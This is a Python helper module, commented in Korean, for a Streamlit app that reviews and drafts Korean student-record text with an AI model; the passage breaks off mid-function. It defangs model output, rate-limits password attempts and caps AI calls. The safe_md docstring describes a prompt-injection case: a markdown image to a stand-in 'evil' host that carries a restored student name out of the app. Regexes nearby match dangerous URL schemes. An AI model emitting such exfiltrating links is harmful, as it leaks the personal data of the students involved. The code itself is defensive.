# -*- coding: utf-8 -*-
"""app.py 전용 순수 도우미 (Streamlit 비의존 — 단위 테스트 가능).

- 화면 라벨 상수(모드 라디오 등) — 앱과 AppTest가 함께 쓴다.
- safe_md: 모델 출력(마스킹 복원 후)을 st.markdown 계열로 보일 때 이미지·링크·URL·HTML을 무력화.
- apply_proofread_items: 오탈자 교정을 '원문에서 한 곳으로 특정되는 경우'에만 1회 반영.
- LoginLimiter / GlobalFailureCounter: 접근 암호 실패 지연·잠금.
- undo_context: 되돌리기 스택이 다른 학생/입력으로 새지 않게 입력 서명으로 묶는다.
- CallMeter / BatchControl / wrap_ai: 세션 AI 호출 상한, 일괄 작업 조기 중단, 세션 모델 주입.
"""

from __future__ import annotations

import functools
import hashlib
import re
import threading
import time
from collections import deque

from core.undo import has_undo, undo_stack_key

# ──────────────────────────────────────────────
# 화면 라벨 (테스트와 공유)
# ──────────────────────────────────────────────
MODE_KEY = "mode"
MODE_REVIEW = "🔍 기재 금지 표현 검토"
MODE_DRAFT = "✍️ 초안 쓰기 (세특·창체·행특)"
MODE_GUIDE = "📖 사용 안내"
MODE_OPTIONS = (MODE_REVIEW, MODE_DRAFT, MODE_GUIDE)
# 첫 화면 작업 카드의 한 줄 설명(라디오 captions — 옵션 문자열은 그대로 둔다)
MODE_CAPTIONS = (
    "생기부 글에서 쓰면 안 되는 표현을 찾아 고쳐요",
    "자기평가서·메모로 세특·창체·행특 초안을 만들어요",
    "처음이면 여기부터 · 3분 안내",
)
# 작업 카드 둘째 줄 — 쓰임 예시 한 줄
MODE_EXAMPLES = ("예: 이미 쓴 세특 점검", "예: 자기평가서로 새로 쓰기", "예: 무엇부터 할지 한눈에 보기")
# 카드에 실제로 넘기는 captions: 설명 + 줄바꿈(마크다운 두 칸 공백) + 예시
MODE_CARD_CAPTIONS = tuple(f"{c}  \n{e}" for c, e in zip(MODE_CAPTIONS, MODE_EXAMPLES))
# 모드별 포인트 색 표식(core/theme.py .lp-mode-*) · 모드 바 아래 한 줄 소개
MODE_SLUG = {MODE_REVIEW: "review", MODE_DRAFT: "draft", MODE_GUIDE: "guide"}
MODE_INTRO = {
    MODE_REVIEW: "AI가 금지 표현을 찾아 고칠 곳을 알려줘요",
    MODE_DRAFT: "자기평가서·메모로 초안을 써 드려요",
    MODE_GUIDE: "처음 쓰는 분을 위한 짧은 사용 안내예요",
}
# 입력 방식 카드 설명 (파일 · 붙여넣기 · 화면 캡처·사진 순서)
INPUT_METHOD_CAPTIONS = ("한글·워드·PDF·명렬표 엑셀", "글을 복사해 그대로 붙이기", "캡처·사진·스캔본")
# 처음 화면(아무 입력·결과 없음) 판정에 쓰는 세션 키
FRESH_STATE_KEYS = (
    "input_text", "review_files", "image_transcript", "review_result", "batch_review",
    "draft_text", "batch_drafts", "performance_text",
    "draft_subject", "observations_text", "eval_files", "draft_variants",
)
# 같은 판정에 쓰는 접두 키(창체·행특 영역별 입력칸 — 영역마다 key가 다르다)
FRESH_STATE_PREFIXES = ("act_sec_draft_text_",)
# 실제 실행 결과(검토·초안)가 있는지 — 첫 화면을 언제 접을지
RESULT_STATE_KEYS = ("review_result", "batch_review", "draft_text", "batch_drafts", "draft_variants")


def _filled(v) -> bool:
    if isinstance(v, str):
        return bool(v.strip())
    return bool(v)


def is_fresh_state(state) -> bool:
    """입력·결과가 하나도 없으면 True (첫 화면 = 작업 카드 3장)."""
    if any(_filled(state.get(k)) for k in FRESH_STATE_KEYS):
        return False
    try:
        keys = list(state.keys())
    except Exception:
        keys = []
    for k in keys:
        if isinstance(k, str) and k.startswith(FRESH_STATE_PREFIXES) and _filled(state.get(k)):
            return False
    return True


def has_result_state(state) -> bool:
    """검토·초안 실행 결과가 하나라도 있으면 True."""
    return any(_filled(state.get(k)) for k in RESULT_STATE_KEYS)

DRAFT_EDIT_LABEL = "초안 — 여기서 고친 내용이 점검·다운로드에 반영됩니다"
REVISED_EDIT_LABEL = "수정본 — 여기서 고친 내용이 점검·다운로드에 반영됩니다"

EMPTY_FILE_ERROR = "빈 파일"
AUTH_SETUP_ERROR = "관리자 설정 필요"


# ──────────────────────────────────────────────
# 서명(해시)
# ──────────────────────────────────────────────
def _feed(h, part) -> None:
    if part is None:
        h.update(b"\x00N")
    elif isinstance(part, bytes):
        h.update(b"\x00B" + len(part).to_bytes(8, "big") + part)
    elif isinstance(part, str):
        b = part.encode("utf-8", "surrogatepass")
        h.update(b"\x00S" + len(b).to_bytes(8, "big") + b)
    elif isinstance(part, (list, tuple)):
        h.update(b"\x00L" + len(part).to_bytes(8, "big"))
        for p in part:
            _feed(h, p)
    elif isinstance(part, dict):
        h.update(b"\x00D" + len(part).to_bytes(8, "big"))
        for k in sorted(part, key=str):
            _feed(h, str(k))
            _feed(h, part[k])
    elif isinstance(part, (set, frozenset)):
        _feed(h, sorted(str(x) for x in part))
    else:
        _feed(h, repr(part))


def text_sig(*parts) -> str:
    """문자열·목록·튜플·dict를 길이 접두 방식으로 이어 SHA-256 hex로 만든다(경계 충돌 없음)."""
    h = hashlib.sha256()
    for p in parts:
        _feed(h, p)
    return h.hexdigest()


# ──────────────────────────────────────────────
# 모델 출력 마크다운 무력화
# ──────────────────────────────────────────────
_SCHEME_RE = re.compile(r"(?i)\b([a-z][a-z0-9+.\-]{1,15})\s*:\s*//")
_DANGER_SCHEME_RE = re.compile(r"(?i)\b(javascript|data|vbscript|file|blob)\s*:")
_WWW_RE = re.compile(r"(?i)\bwww\.")
_MD_ESCAPE_RE = re.compile(r"([\\`*_{}\[\]()#+!|<>~$:])")
_MD_MIN_ESCAPE_RE = re.compile(r"([\\\[\]<>$])")


def _defang_urls(s: str) -> str:
    s = _SCHEME_RE.sub(lambda m: f"{m.group(1)}[:]//", s)
    s = _DANGER_SCHEME_RE.sub(lambda m: f"{m.group(1)}[:]", s)
    return _WWW_RE.sub(lambda m: m.group(0)[:3] + "[.]", s)


def safe_md(text) -> str:
    """모델이 만든 문구를 st.markdown/caption/warning 등에 안전하게 넣는다.

    프롬프트 주입으로 '![x](https://evil/?n=<복원된 이름>)' 같은 이미지·링크가 들어와도
    브라우저가 외부로 요청하지 않도록 URL을 무력화(https[:]//)하고 마크다운·HTML 기호를
    모두 백슬래시 이스케이프한다(보이는 글자는 그대로).
    """
    s = _defang_urls(str("" if text is None else text))
    return _MD_ESCAPE_RE.sub(r"\\\1", s)


def defang_md(text) -> str:
    """굵게(**) 등 서식은 살리고 이미지·링크·URL·HTML·수식만 무력화한다(규칙 경고문 등)."""
    s = _defang_urls(str("" if text is None else text))
    return _MD_MIN_ESCAPE_RE.sub(r"\\\1", s)


# ──────────────────────────────────────────────
# 입력 길이 상한
# ──────────────────────────────────────────────
def cap_text(text, limit: int) -> tuple[str, bool]:
    """limit자를 넘으면 잘라 (본문, 잘림 여부)를 돌려준다."""
    s = "" if text is None else str(text)
    if limit and len(s) > limit:
        return s[:limit], True
    return s, False


# ──────────────────────────────────────────────
# 오탈자 교정 반영 (문맥 기반 단일 치환)
# ──────────────────────────────────────────────
def apply_proofread_items(text: str, items: list[dict]) -> dict:
    """교정 항목을 원문에 '한 곳으로 특정될 때만' 1회씩 반영한다.

    - 항목에 context(앞뒤 단어를 포함한 원문 구절)가 있고 그 구절이 본문에 한 번만 나오면
      그 구절 안의 wrong만 바꾼다.
    - 아니면 wrong이 본문에 정확히 한 번 나올 때만 바꾼다.
    - 두 번 이상이면 어느 곳인지 모호하므로 건너뛰고(ambiguous), 없으면 missing.
    반환: {text, applied, ambiguous, missing}
    """
    out = text or ""
    applied: list[dict] = []
    ambiguous: list[dict] = []
    missing: list[dict] = []
    for it in items or []:
        wrong = str(it.get("wrong") or "")
        correct = str(it.get("correct") or "")
        if not wrong or wrong == correct:
            continue
        ctx = str(it.get("context") or "")
        if ctx and wrong in ctx and out.count(ctx) == 1:
            out = out.replace(ctx, ctx.replace(wrong, correct, 1), 1)
            applied.append(it)
            continue
        n = out.count(wrong)
        if n == 1:
            out = out.replace(wrong, correct, 1)
            applied.append(it)
        elif n == 0:
            missing.append(it)
        else:
            ambiguous.append(it)
    return {"text": out, "applied": applied, "ambiguous": ambiguous, "missing": missing}


# ──────────────────────────────────────────────
# 접근 암호 실패 제한
# ──────────────────────────────────────────────
class LoginLimiter:
    """세션별 실패 횟수에 따라 지수 지연(상한 max_delay)과 잠금(max_fails회 → lockout_s초)."""

    def __init__(
        self,
        max_fails: int = 8,
        lockout_s: float = 300.0,
        base_delay: float = 0.5,
        max_delay: float = 10.0,
        clock=time.time,
    ):
        self.max_fails = max_fails
        self.lockout_s = lockout_s
        self.base_delay = base_delay
        self.max_delay = max_delay
        self.clock = clock

    def locked_for(self, state: dict) -> float:
        """잠금 남은 초(0이면 시도 가능). 잠금이 끝나면 실패 횟수를 초기화한다."""
        until = float(state.get("locked_until") or 0)
        if not until:
            return 0.0
        rem = until - self.clock()
        if rem <= 0:
            state["locked_until"] = 0
            state["fails"] = 0
            return 0.0
        return rem

    def delay_for(self, state: dict) -> float:
        n = int(state.get("fails") or 0)
        if n <= 0:
            return 0.0
        return min(self.base_delay * (2 ** (n - 1)), self.max_delay)

    def record_failure(self, state: dict) -> None:
        state["fails"] = int(state.get("fails") or 0) + 1
        if state["fails"] >= self.max_fails:
            state["locked_until"] = self.clock() + self.lockout_s

    def record_success(self, state: dict) -> None:
        state["fails"] = 0
        state["locked_until"] = 0


class GlobalFailureCounter:
    """프로세스 전체 실패 감지 — 잠그지 않고 '늦추기'만 한다(정상 사용자도 언제든 시도 가능).

    1) 급증: window_s(기본 60초) 안 실패가 threshold 이상이면 (초과분+1)×step초(상한 max_penalty).
    2) 지속: sustain_window_s(기본 15분) 안 실패가 sustain_threshold의 k배를 넘으면 단계 k로 보고
       지연을 2^k배로 키운다(최소 step초부터, 상한 max_total_penalty). 느리게 계속되는 대입 공격도
       시도당 비용이 점점 커지지만, 지연은 언제나 상한이 있어 정상 사용자를 막지 않는다.
    개인정보는 담지 않는다(실패 시각만).
    """

    MAX_LEVEL = 6
    HOUR_WINDOW = 3600.0

    def __init__(
        self,
        window_s: float = 60.0,
        threshold: int = 20,
        step: float = 0.5,
        max_penalty: float = 5.0,
        clock=time.time,
        *,
        sustain_window_s: float = 900.0,
        sustain_threshold: int = 60,
        max_total_penalty: float = 20.0,
        hourly_cap: int = 300,
        flood_delay: float = 60.0,
    ):
        self.window_s = window_s
        self.threshold = threshold
        self.step = step
        self.max_penalty = max_penalty
        self.clock = clock
        self.sustain_window_s = max(float(sustain_window_s), float(window_s))
        self.sustain_threshold = int(sustain_threshold)
        self.max_total_penalty = max(float(max_total_penalty), float(max_penalty))
        # 시간당 실패 상한: 넘으면 모든 실패 응답에 같은 최대 지연(flood_delay). 잠금은 아니다.
        self.hourly_cap = int(hourly_cap)
        self.flood_delay = float(flood_delay)
        self._keep_s = max(self.sustain_window_s, self.HOUR_WINDOW)
        self._lock = threading.Lock()
        self._times: deque = deque()

    def _trim(self, now: float) -> None:
        while self._times and now - self._times[0] > self._keep_s:
            self._times.popleft()

    def record(self) -> None:
        with self._lock:
            now = self.clock()
            self._trim(now)
            self._times.append(now)
            # 메모리 상한
            while len(self._times) > 10_000:
                self._times.popleft()

    def _counts3(self) -> tuple[int, int, int]:
        """(짧은 창 실패 수, 지속 창 실패 수, 1시간 실패 수)."""
        with self._lock:
            now = self.clock()
            self._trim(now)
            short = sustain = hour = 0
            for t in reversed(self._times):
                age = now - t
                if age <= self.window_s:
                    short += 1
                if age <= self.sustain_window_s:
                    sustain += 1
                if age <= self.HOUR_WINDOW:
                    hour += 1
                else:
                    break
            if self._keep_s > self.HOUR_WINDOW:
                sustain = sum(1 for t in self._times if now - t <= self.sustain_window_s)
            return short, sustain, hour

    def _counts(self) -> tuple[int, int]:
        """(짧은 창 실패 수, 지속 창 실패 수)."""
        short, sustain, _ = self._counts3()
        return short, sustain

    def hourly(self) -> int:
        """최근 1시간 실패 수."""
        return self._counts3()[2]

    def flooded(self) -> bool:
        """시간당 실패 상한(hourly_cap)을 넘었는지 — 넘으면 실패 응답마다 flood_delay(균일)."""
        return self.hourly_cap > 0 and self.hourly() > self.hourly_cap

    def recent(self) -> int:
        return self._counts()[0]

    def level(self) -> int:
        """지속 실패 단계(0 = 평상시). 화면 안내·테스트용."""
        if self.sustain_threshold <= 0:
            return 0
        return min(self._counts()[1] // self.sustain_threshold, self.MAX_LEVEL)

    def penalty(self) -> float:
        short, long_n = self._counts()
        base = 0.0
        if short >= self.threshold:
            base = min((short - self.threshold + 1) * self.step, self.max_penalty)
        lvl = min(long_n // self.sustain_threshold, self.MAX_LEVEL) if self.sustain_threshold > 0 else 0
        if lvl <= 0:
            return base
        return min(max(base, self.step) * (2 ** lvl), self.max_total_penalty)


AUTH_TOTAL_DELAY_CAP = 30.0  # 세션 지연 + 전체 지연의 합 상한(초) — 어떤 경우에도 이보다 오래 막지 않는다

# ── 전체 실패 지연 단계 설정 (환경변수 또는 secrets.toml 같은 키로 조정) ──
# 이름                     기본   허용 범위       뜻
# LP_GLOBAL_FAIL_STEP       60    10 ~ 10000     지속 창 안 실패가 이 수의 k배를 넘으면 단계 k(지연 2^k배)
# LP_GLOBAL_SUSTAIN_WINDOW  900   60 ~ 86400     지속 실패를 세는 창(초)
# LP_GLOBAL_DELAY_MAX       20    5 ~ 120        전체 지연(급증+지속) 상한(초, 급증 상한 5초 이상)
# LP_AUTH_DELAY_CAP         30    1 ~ 300        세션 지연 + 전체 지연의 합 상한(초) — 하드 잠금은 없다
# 값이 없거나 숫자가 아니거나 NaN·무한대이면 기본값, 범위를 벗어나면 경계값으로 자른다(설정 실수로
# 보호가 꺼지거나 정상 사용자가 몇 분씩 막히지 않게). 우선순위: 환경변수 > secrets > 기본값.
LOGIN_TIER_SPECS: dict[str, tuple[float, float, float]] = {
    "LP_GLOBAL_FAIL_STEP": (60, 10, 10_000),
    "LP_GLOBAL_SUSTAIN_WINDOW": (900, 60, 86_400),
    "LP_GLOBAL_DELAY_MAX": (20, 5, 120),
    "LP_AUTH_DELAY_CAP": (AUTH_TOTAL_DELAY_CAP, 1, 300),
}


def _setting_num(raw, default: float, lo: float, hi: float) -> float:
    if raw is None or isinstance(raw, bool):
        return float(default)
    try:
        v = float(str(raw).strip()) if not isinstance(raw, (int, float)) else float(raw)
    except (TypeError, ValueError):
        return float(default)
    if v != v or v in (float("inf"), float("-inf")):
        return float(default)
    return float(min(max(v, lo), hi))


def login_tier_settings(env=None, secrets=None) -> dict[str, float]:
    """로그인 전체 지연 단계 설정(LOGIN_TIER_SPECS) — 범위로 자른 값만 돌려준다.

    env 기본은 os.environ, secrets는 dict 비슷한 객체(없으면 무시). 읽기 오류는 기본값으로 대신한다.
    """
    out = _read_specs(LOGIN_TIER_SPECS, env, secrets)
    out["LP_GLOBAL_FAIL_STEP"] = float(int(out["LP_GLOBAL_FAIL_STEP"]))
    return out


# ── 시간당 실패 상한(병렬 대입 방어) — 넘으면 모든 '실패' 응답에 같은 최대 지연. 맞는 암호는 지연 없이 통과 ──
# LP_GLOBAL_HOURLY_CAP   300   30 ~ 100000   최근 1시간 전체 실패가 이 수를 넘으면 실패마다 균일 지연
# LP_GLOBAL_FLOOD_DELAY  60    5 ~ 300       그때 실패 응답 지연(초)
LOGIN_FLOOD_SPECS: dict[str, tuple[float, float, float]] = {
    "LP_GLOBAL_HOURLY_CAP": (300, 30, 100_000),
    "LP_GLOBAL_FLOOD_DELAY": (60, 5, 300),
}


def login_flood_settings(env=None, secrets=None) -> dict[str, float]:
    """LOGIN_FLOOD_SPECS 값(환경변수 > secrets > 기본값, 범위로 자름)."""
    out = _read_specs(LOGIN_FLOOD_SPECS, env, secrets)
    out["LP_GLOBAL_HOURLY_CAP"] = float(int(out["LP_GLOBAL_HOURLY_CAP"]))
    return out


def _read_specs(specs, env, secrets) -> dict[str, float]:
    import os

    env = os.environ if env is None else env
    out: dict[str, float] = {}
    for name, (default, lo, hi) in specs.items():
        raw = None
        try:
            raw = env.get(name)
        except Exception:
            raw = None
        if (raw is None or str(raw).strip() == "") and secrets is not None:
            try:
                raw = secrets.get(name)
            except Exception:
                raw = None
        out[name] = _setting_num(raw, default, lo, hi)
    return out


MIN_PASSWORD_LEN = 10
WEAK_PASSWORD_NOTICE = (
    "관리자 안내: 접근 암호(APP_PASSWORD)가 10자 미만으로 짧습니다. "
    "추측하기 어려운 10자 이상 문자열로 바꿔 주세요(secrets 설정)."
)


def weak_password_notice(password) -> str:
    """암호가 설정돼 있고 MIN_PASSWORD_LEN 미만이면 안내 문구, 아니면 "". 암호 값은 문구에 넣지 않는다."""
    n = len(str(password or ""))
    return WEAK_PASSWORD_NOTICE if 0 < n < MIN_PASSWORD_LEN else ""


def auth_sleep(seconds: float) -> None:
    """로그인 지연 대기. 테스트는 이 함수를 바꿔 끼운다(time.sleep 전역 패치 금지 — AppTest 대기 루프)."""
    if seconds > 0:
        time.sleep(seconds)


def attempt_login(
    password: str,
    correct: str,
    state: dict,
    limiter: LoginLimiter,
    glob: GlobalFailureCounter | None = None,
    *,
    sleeper=None,
    cap: float = AUTH_TOTAL_DELAY_CAP,
) -> tuple[str, float]:
    """암호 1회 시도: 세션 잠금 확인 → 상수 시간 비교 → 실패일 때만 지연.

    반환 (결과, 대기 초): 결과는 'empty' | 'locked' | 'ok' | 'fail'.
    - 성공은 지연 없이 곧바로 통과한다(전체 실패 급증이 정상 로그인을 막는 DoS 방지).
    - 실패 응답만 (세션 지연 + 전체 지연, 상한 cap)을 기다린다. 전체 실패가 시간당 상한
      (glob.hourly_cap)을 넘으면 실패마다 균일 최대 지연(glob.flood_delay, cap과 무관).
    잠금(세션 max_fails)은 그 세션에만 걸리고, 전체 카운터는 지연만 늘린다(하드 잠금 없음).
    sleeper가 없으면 이 모듈의 auth_sleep을 호출 시점에 찾아 쓴다(테스트에서 바꿔 끼울 수 있게).
    """
    import hmac

    pw = str(password or "")
    if not pw:
        return "empty", 0.0
    if limiter.locked_for(state) > 0:
        return "locked", 0.0
    good = str(correct or "")
    if good and hmac.compare_digest(pw.encode("utf-8"), good.encode("utf-8")):
        limiter.record_success(state)
        return "ok", 0.0
    # 실패: 이번 시도 전 기준의 세션·전체 지연(기존 수치와 같게) → 기록 → 대기
    delay = limiter.delay_for(state)
    flood = False
    if glob is not None:
        delay += glob.penalty()
        flood = glob.flooded()
    delay = max(0.0, min(delay, float(cap)))
    if flood:
        delay = max(0.0, float(getattr(glob, "flood_delay", delay)))
    limiter.record_failure(state)
    if glob is not None:
        glob.record()
    if delay > 0:
        (sleeper or globals()["auth_sleep"])(delay)
    return "fail", delay


# ──────────────────────────────────────────────
# 되돌리기 입력 서명
# ──────────────────────────────────────────────
UNDO_SIG_PREFIX = "__undo_sig__"


def undo_context(store, state_key: str, sig: str) -> bool:
    """state_key 되돌리기 스택이 sig(입력 서명)와 같은 맥락이면 True.

    다르면(다른 학생·새 입력) 스택을 비우고 새 서명을 기록한 뒤 False.
    """
    k = UNDO_SIG_PREFIX + state_key
    if store.get(k) == sig:
        return True
    store.pop(undo_stack_key(state_key), None)
    store[k] = sig
    return False


def clear_undo(store, *state_keys: str) -> None:
    """state_keys의 되돌리기 스택과 서명을 지운다."""
    for key in state_keys:
        store.pop(undo_stack_key(key), None)
        store.pop(UNDO_SIG_PREFIX + key, None)


def undo_visible(store, state_key: str, sig: str | None = None) -> bool:
    """되돌릴 값이 있고, sig가 주어지면 기록된 서명과 일치할 때만 True."""
    if not has_undo(store, state_key):
        return False
    if sig is None:
        return True
    stored = store.get(UNDO_SIG_PREFIX + state_key)
    return stored is None or stored == sig


# ──────────────────────────────────────────────
# AI 호출 상한 · 일괄 중단 · 세션 모델 주입
# ──────────────────────────────────────────────
AUTH_ERROR_RE = re.compile(
    r"\b40[13]\b|UNAUTHENTICATED|PERMISSION_DENIED|API[_ ]?KEY|INVALID_ARGUMENT.*key",
    re.IGNORECASE,
)
_RATE_MARKERS = ("429", "resource_exhausted", "resource exhausted", "rate limit", "quota")


class AiBudgetExceeded(RuntimeError):
    """세션 AI 호출 상한 초과."""


class BatchAborted(RuntimeError):
    """앞선 치명적 오류로 일괄 작업의 남은 호출을 건너뜀."""


def classify_ai_error(e: BaseException) -> str | None:
    """'credit' | 'auth' | 'rate' | 'budget' | 'server_limit' | None."""
    if isinstance(e, AiBudgetExceeded):
        return "budget"
    try:
        from core.gemini import GeminiCreditError, ServerCallLimitError

        if isinstance(e, ServerCallLimitError):
            return "server_limit"
        if isinstance(e, GeminiCreditError):
            return "credit"
    except Exception:  # pragma: no cover
        pass
    msg = str(e)
    if AUTH_ERROR_RE.search(msg):
        return "auth"
    low = msg.lower()
    if any(m in low for m in _RATE_MARKERS):
        return "rate"
    return None


ABORT_REASONS = {
    "credit": "API 크레딧 소진·결제 문제",
    "auth": "API 키 인증 오류(401·403)",
    "rate": "요청 한도(429) 오류가 연속 발생",
    "budget": "이번 세션 AI 호출 한도 도달",
    "server_limit": "지금 AI 사용이 많아 잠시 멈춤(잠시 뒤 실패한 항목만 다시 실행)",
}


class CallMeter:
    """세션 AI 호출 수 계량(스레드 안전). cap을 넘으면 AiBudgetExceeded."""

    def __init__(self, cap: int = 500):
        self.cap = int(cap)
        self.n = 0
        self._lock = threading.Lock()

    def take(self, k: int = 1) -> None:
        with self._lock:
            if self.cap and self.n + k > self.cap:
                raise AiBudgetExceeded(
                    f"이번 세션의 AI 호출 한도({self.cap}회)에 도달했습니다. "
                    "결과를 내려받은 뒤 새 창에서 다시 시작하거나 관리자에게 문의하세요."
                )
            self.n += k

    def near_limit(self, ratio: float = 0.8) -> bool:
        return bool(self.cap) and self.n >= self.cap * ratio


class BatchControl:
    """일괄 작업 공유 중단 신호. 크레딧·인증·호출 한도 오류는 즉시, 429는 연속 N회에 중단."""

    def __init__(self, max_rate_streak: int = 5):
        self.event = threading.Event()
        self.reason = ""
        self.skipped = 0
        self.max_rate_streak = max_rate_streak
        self._streak = 0
        self._lock = threading.Lock()

    @property
    def aborted(self) -> bool:
        return self.event.is_set()

    def abort(self, reason: str) -> None:
        with self._lock:
            if not self.event.is_set():
                self.reason = reason
                self.event.set()

    def check(self) -> None:
        if self.event.is_set():
            with self._lock:
                self.skipped += 1
            raise BatchAborted(f"일괄 작업 중단 — {self.reason} (남은 항목은 호출하지 않음)")

    def note_error(self, e: BaseException) -> None:
        if isinstance(e, BatchAborted):
            return
        kind = classify_ai_error(e)
        if kind == "server_limit":
            # 분당·일일 안내 문구(숫자·개인정보 없음)를 그대로 사유로 쓴다.
            self.abort(str(e) or ABORT_REASONS[kind])
        elif kind in ("credit", "auth", "budget"):
            self.abort(ABORT_REASONS[kind])
        elif kind == "rate":
            with self._lock:
                self._streak += 1
                hit = self._streak >= self.max_rate_streak
            if hit:
                self.abort(ABORT_REASONS["rate"])

    def note_ok(self) -> None:
        with self._lock:
            self._streak = 0


def wrap_ai(fn, *, meter=None, model_getter=None, batch_getter=None, guide_getter=None):
    """core.gemini 공개 함수를 감싼다: 일괄 중단 확인 → 호출 수 계량 → model= 주입 → 오류 분류.

    model_getter()가 값을 주고 호출부가 model=을 주지 않았으면 세션 모델을 넣는다
    (프로세스 전역 set_active_model에 기대지 않음).
    guide_getter()가 core.schoolguide.GuideContext를 주면 호출 동안 그 설정(본교 지침 반영)을
    건다 — 일괄 작업 스레드에서도 세션 설정을 그대로 따른다.
    """
    from core import schoolguide

    @functools.wraps(fn)
    def call(*args, **kwargs):
        ctl = batch_getter() if batch_getter else None
        if ctl is not None:
            ctl.check()
        if model_getter is not None and "model" not in kwargs:
            m = model_getter()
            if m:
                kwargs["model"] = m
        guide_ctx = None
        if guide_getter is not None:
            try:
                guide_ctx = guide_getter()
            except Exception:
                guide_ctx = None
        try:
            if meter is not None:
                meter.take()
            if guide_getter is not None:
                with schoolguide.activated(guide_ctx):
                    out = fn(*args, **kwargs)
            else:
                out = fn(*args, **kwargs)
        except BaseException as e:
            if ctl is not None:
                ctl.note_error(e)
            raise
        if ctl is not None:
            ctl.note_ok()
        return out

    call.__wrapped_ai__ = True
    return call


# ──────────────────────────────────────────────
# 일괄 작업 도우미 (실패 재시도 · 요약표 · 필터)
# ──────────────────────────────────────────────
BATCH_FILTER_ALL = "전체"
BATCH_FILTER_PROBLEM = "문제만"
BATCH_FILTER_OVER = "분량 초과"
BATCH_FILTER_MODES = (BATCH_FILTER_ALL, BATCH_FILTER_PROBLEM, BATCH_FILTER_OVER)


def _is_failed(r) -> bool:
    if r is None or isinstance(r, BaseException):
        return True
    if isinstance(r, dict):
        return bool(r.get("error"))
    return False


def failed_indices(results) -> list[int]:
    """실패한 항목 번호 목록. None·예외 객체·error 값이 있는 dict를 실패로 본다."""
    return [i for i, r in enumerate(results or []) if _is_failed(r)]


def merge_retry_results(results, idx_to_result: dict) -> list:
    """재시도 결과({번호: 결과})를 원래 순서 목록에 끼워 넣은 새 목록 (입력은 바꾸지 않음).

    범위를 벗어난 번호는 무시한다.
    """
    out = list(results or [])
    for i, r in (idx_to_result or {}).items():
        try:
            k = int(i)
        except (TypeError, ValueError):
            continue
        if 0 <= k < len(out):
            out[k] = r
    return out


def _quality_avg(q) -> float | None:
    """core.gemini.quality_avg와 같은 계산(1~5 점수 평균) — gemini 모듈을 불러오지 않는다."""
    if not isinstance(q, dict):
        return None
    vals = []
    for s in q.get("scores", []) or []:
        v = s.get("score") if isinstance(s, dict) else None
        try:
            v = float(v)
        except (TypeError, ValueError):
            continue
        if v != v:  # NaN
            continue
        vals.append(min(5.0, max(1.0, v)))
    return sum(vals) / len(vals) if vals else None


def batch_summary_rows(batch, limit_chars: int, use_bytes: bool = False) -> list[dict]:
    """일괄 결과 목록 → 요약표 행 [{name, length, over_limit, risk_count, quality, proofread_count, error}].

    - 분량 본문: revised → draft → text 순으로 처음 있는 값(내보내기와 같은 본문).
    - length: use_bytes면 NEIS 바이트, 아니면 글자 수. 한도는 limit_chars(바이트면 ×3), 0이면 한도 없음.
    - risk_count: findings 수(없으면 0). quality: 품질 평균(1~5, 소수 첫째 자리) 또는 None.
    - proofread_count: 오탈자 수(검사 안 했으면 None). error: 실패 사유(없으면 '').
    """
    from core.rules import neis_bytes

    lim = int(limit_chars or 0)
    cap = lim * 3 if use_bytes else lim
    rows: list[dict] = []
    for b in batch or []:
        b = b if isinstance(b, dict) else {}
        body = b.get("revised") or b.get("draft") or b.get("text") or ""
        length = neis_bytes(body) if use_bytes else len(body)
        q = _quality_avg(b.get("quality"))
        pr = b.get("proofread")
        rows.append(
            {
                "name": str(b.get("name") or ""),
                "length": length,
                "over_limit": bool(cap) and length > cap,
                "risk_count": len(b.get("findings") or []),
                "quality": round(q, 1) if q is not None else None,
                "proofread_count": len(pr) if isinstance(pr, (list, tuple)) else None,
                "error": str(b.get("error") or ""),
            }
        )
    return rows


def filter_batch_rows(rows, mode: str) -> list[dict]:
    """요약표 행 필터: '전체' | '문제만'(실패·분량 초과·검출·오탈자 있음) | '분량 초과'. 모르는 값은 전체."""
    rows = list(rows or [])
    if mode == BATCH_FILTER_OVER:
        return [r for r in rows if r.get("over_limit")]
    if mode == BATCH_FILTER_PROBLEM:
        return [
            r
            for r in rows
            if r.get("error")
            or r.get("over_limit")
            or (r.get("risk_count") or 0) > 0
            or (r.get("proofread_count") or 0) > 0
        ]
    return rows


# ──────────────────────────────────────────────
# 일괄 작업 도우미 2 (재시도 대상 · 초안→검토 · 학생 이동 · 내보내기)
# ──────────────────────────────────────────────
BATCH_DETAIL_PAGE = 20  # 학생별 상세를 한 번에 그리는 최대 수('더 보기'로 늘림)


def review_retry_indices(batch) -> list[int]:
    """일괄 검토에서 다시 시도할 항목 번호.

    오류(파일 읽기 실패·빈 파일) 없이 AI 문맥 검사만 실패(ai_ok=False, 규칙 기반 결과만)했고
    본문이 있는 항목. 파일 오류는 다시 해도 같으므로 제외한다.
    """
    out: list[int] = []
    for i, b in enumerate(batch or []):
        if not isinstance(b, dict) or b.get("error"):
            continue
        if b.get("ai_ok", True) is False and str(b.get("text") or "").strip():
            out.append(i)
    return out


def draft_retry_indices(batch, inputs) -> list[int]:
    """일괄 초안에서 다시 시도할 항목 번호: 실패 항목 중 원래 입력에 읽기 오류가 없는 것."""
    inputs = list(inputs or [])
    out: list[int] = []
    for i in failed_indices(batch):
        if i >= len(inputs):
            continue
        entry = inputs[i]
        err = entry[2] if isinstance(entry, (list, tuple)) and len(entry) > 2 else ""
        if not err:
            out.append(i)
    return out


def drafts_to_review_inputs(batch) -> list[tuple[str, str, str, str]]:
    """성공한 일괄 초안 → 일괄 검토 입력 (이름, 초안, '', 학생별 진로)."""
    out: list[tuple[str, str, str, str]] = []
    for b in batch or []:
        if not isinstance(b, dict) or b.get("error"):
            continue
        draft = str(b.get("draft") or "")
        if not draft.strip():
            continue
        out.append((str(b.get("name") or ""), draft, "", str(b.get("row_major") or "")))
    return out


def nav_step(options, current, delta: int):
    """학생 이동: options에서 current 기준 delta만큼 옮긴 값(양 끝에서 멈춤). 없으면 첫 값."""
    opts = list(options or [])
    if not opts:
        return None
    if current not in opts:
        return opts[0]
    i = opts.index(current) + int(delta)
    return opts[max(0, min(len(opts) - 1, i))]


def visible_detail_names(names, selected, limit: int = BATCH_DETAIL_PAGE) -> list[str]:
    """상세를 그릴 이름: 앞쪽 limit명 + (범위 밖이면) 선택된 학생."""
    names = list(names or [])
    lim = max(1, int(limit or BATCH_DETAIL_PAGE))
    out = names[:lim]
    if selected in names and selected not in out:
        out.append(selected)
    return out


def merge_mask_words(base, extra) -> list[str]:
    """마스킹 단어 목록 합치기 (앞뒤 공백 제거·빈 값 제외·중복 없이 순서 유지)."""
    out: list[str] = []
    for w in list(base or []) + list(extra or []):
        s = str(w or "").strip()
        if s and s not in out:
